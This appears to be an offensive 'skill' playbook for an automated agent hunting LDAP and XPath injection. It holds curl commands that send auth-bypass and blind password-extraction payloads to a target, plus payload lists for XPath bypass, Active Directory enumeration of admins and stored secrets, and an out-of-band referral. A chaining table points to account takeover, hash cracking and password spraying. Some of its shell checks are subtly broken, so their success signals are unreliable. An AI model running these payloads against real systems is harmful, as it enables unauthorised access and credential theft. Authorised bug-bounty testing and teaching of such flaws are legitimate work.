---
name: hunt-ldap
description: "Hunt LDAP Injection and XPath Injection — authentication bypass, blind char-by-char attribute exfiltration, AD user/group enumeration, XML-store XPath bypass. Covers the LDAP special-character set (* ( ) \ NUL /), search-filter-context vs DN-injection, parenthesis-balancing, AND/OR filter logic, and {SSHA}/{CRYPT} userPassword exfil on non-AD directories. Use when target uses LDAP/AD authentication, corporate SSO with a directory backend, an address-book/people-search API, or XML-based data stores queried with XPath."
sources: hackerone_public, owasp, portswigger
report_count: 0
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "Corporate SSO / intranet login pages with LDAP/AD backend"
  - "/api/ldap/*, /api/directory/*, /people, /address-book, /search?dir="
  - "XML-backed auth endpoints"
  - "Error strings: javax.naming.*, LDAP error code 49, Bad search filter, jndi, ldap_search"
requires:
  - "target uses LDAP/AD authentication or directory backend"
  - "target exposes login/auth endpoints with username/password fields"
skip_if:
  - "target uses only external IdP without LDAP backend"
  - "target has no LDAP authentication endpoint"
related_skills:
  hunt-csrf: "LDAP auth bypass can be chained with CSRF for post-auth actions"
  hunt-ato: "Auth bypass leads directly to account takeover"
  hunt-oauth: "LDAP bypass can be chained to OAuth authorization coercion"

## GRAPH

### 1. DETECT_LDAP_BACKEND
type: probe
action: "Detect LDAP backend via error signatures"
run: |
  curl -sI "https://$TARGET/$ENDPOINT" | grep -iE 'naming|InvalidSearchFilter|error code 49|Bad search filter|jndi|ldap_search' && echo "LDAP_SIG_FOUND" || echo "NO_SIG"
pass: "LDAP_SIG_FOUND" → 2. AUTH_BYPASS
fail: "NO_SIG" → 5. NOT_VULNERABLE
note: "Baseline detection using LDAP error signatures"

### 2. AUTH_BYPASS
type: probe
action: "Attempt authentication bypass with balanced parentheses payload"
run: |
  curl -s -w "%{http_code}" -X POST "https://$TARGET/$ENDPOINT" -H "Content-Type: application/json" -d '{"username":"admin))(uid=*","password":"anything"}' -c $SESSION_COOKIE && echo "AUTH_SUCCESS" || echo "AUTH_FAIL"
pass: "AUTH_SUCCESS" → 3. VERIFY
fail: "AUTH_FAIL" → 5. NOT_VULNERABLE
note: "Auth bypass using admin))(uid=* payload; captures session cookie"

### 3. VERIFY
type: probe
action: "Confirm exploitation via blind exfil or XPath injection"
run: |
  # Blind exfil attempt
  curl -s -b $SESSION_COOKIE -X POST "https://$TARGET/$ENDPOINT" -H "Content-Type: application/json" -d '{"username":"admin)(userPassword=*))(|(uid=*","password":"x"}' -w "%{http_code}" | grep -i "200" && echo "VERIFY_SUCCESS" || true
  # XPath injection fallback
  curl -s -X POST "https://$TARGET/$ENDPOINT" --data-urlencode "username=' or '1'='1" --data-urlencode "password=x" -w "%{http_code}" | grep -i "200" && echo "VERIFY_SUCCESS" || true
  # If both failed, signal failure
  echo "VERIFY_FAIL"
pass: "VERIFY_SUCCESS" → 4. WRITE_FINDING
fail: "VERIFY_FAIL" → 5. NOT_VULNERABLE
note: "Blind exfil char extraction or XPath injection confirmation"

### 4. WRITE_FINDING
type: report
severity: Critical
title: "LDAP Injection — Auth Bypass / Data Exfiltration on $TARGET"
evidence:
  - "Auth bypass payload succeeded (admin))(uid=*)"
  - "Blind exfil or XPath injection confirmed via VERIFY step"
  - "LDAP error signatures detected in baseline request"
action: "Document payloads, verify account access, and report to provider"
note: "Severity Critical for auth bypass; High for blind exfil; Medium for enumeration"

### 5. NOT_VULNERABLE
type: report
severity: none
action: "Target appears protected against LDAP injection or no LDAP backend detected"
note: "Record baseline signatures and move on"

## PAYLOADS

### Auth Bypass Payloads
```
admin))(uid=*      # Close uid filter, open OR uid=*
*)(uid=*))(|(uid=*  # Full always-true, self-balancing
admin)(!(userPassword=ZZZ))  # AND NOT a never-set password
admin*             # Simple wildcard suffix
```

### Blind Exfil Payload (char-by-char)
```
admin)(userPassword=<PREFIX><CHAR>*))(|(uid=*
```
Extracts one character at a time using a boolean oracle.

### XPath Injection Payloads
```
' or '1'='1          # Classic bypass
' or ''='            # Minimal bypass
//user[name()='admin' and password/text()='']  # Blind enumeration
```

### AD Enumeration (wildcard)
```
(sAMAccountName=*)  # Enumerate all usernames
(memberOf=*Domain Admins*)  # Find privileged members
(description=*pw*)   # Extract plaintext secrets admins store
```

### OOB Referral (rare but definitive)
```
(uid=*))(referral=ldap://<COLLAB>/x)
```
Triggers server-side dereference to Collaborator for proof.

## VALIDATION

Before reporting, confirm ALL three:
1. The auth bypass payload returned a valid authenticated session (HTTP 200/302) and access to a protected resource.
2. The VERIFY step produced a success indicator via either blind exfil or XPath injection, using a separate request with a known-false control where appropriate.
3. LDAP error signatures are present in the baseline request, confirming the backend technology and ruling out false positives.

False positives to guard against:
- API-only endpoints without HTML login forms (skip via PRECONDITIONS).
- Non-AD directories claiming hash exfil (verify target type).
- Blind exfil without a stable oracle (repeat each char 3× to confirm).

## CHAINS

| Finding | Chain to | Combined impact |
|---|---|---|
| LDAP auth bypass (admin))(uid=*) | hunt-ato | Immediate account takeover with privileged access |
| Blind exfil of userPassword (non-AD) | hunt-crypto | Obtain {SSHA}/{CRYPT} hashes for offline cracking |
| AD enumeration (sAMAccountName) | hunt-ato | Username list for password spray / credential stuffing |
| memberOf enumeration → Domain Admins | hunt-lateral | Targeted privilege escalation |
| description field read (plaintext secrets) | hunt-secrets | Direct credential leak |
| XPath auth bypass on XML store | hunt-xss | Session hijacking via XML-backed auth |

## REFERENCES

- OWASP LDAP Injection Testing Guide (WSTG-INPV-06): https://owasp.org/www-project-web-security-testing-guide/latest/6-Input-Validation/6.2-LDAP-Injection
- PortSwigger Web Security Academy — LDAP Injection labs: https://portswigger.net/web-security-academy
- RFC 4515 — Lightweight Directory Access Protocol (LDAP) String Representation of Search Filters: https://datatracker.ietf.org/doc/html/rfc4515
- Active Directory vs Generic LDAP differences: Microsoft Docs, "Active Directory schema differences"
- HackerOne public reports (search: "LDAP injection bypass")
- PortSwigger Burp Suite Intruder usage for blind exfil: https://portswigger.net/burp/documentation
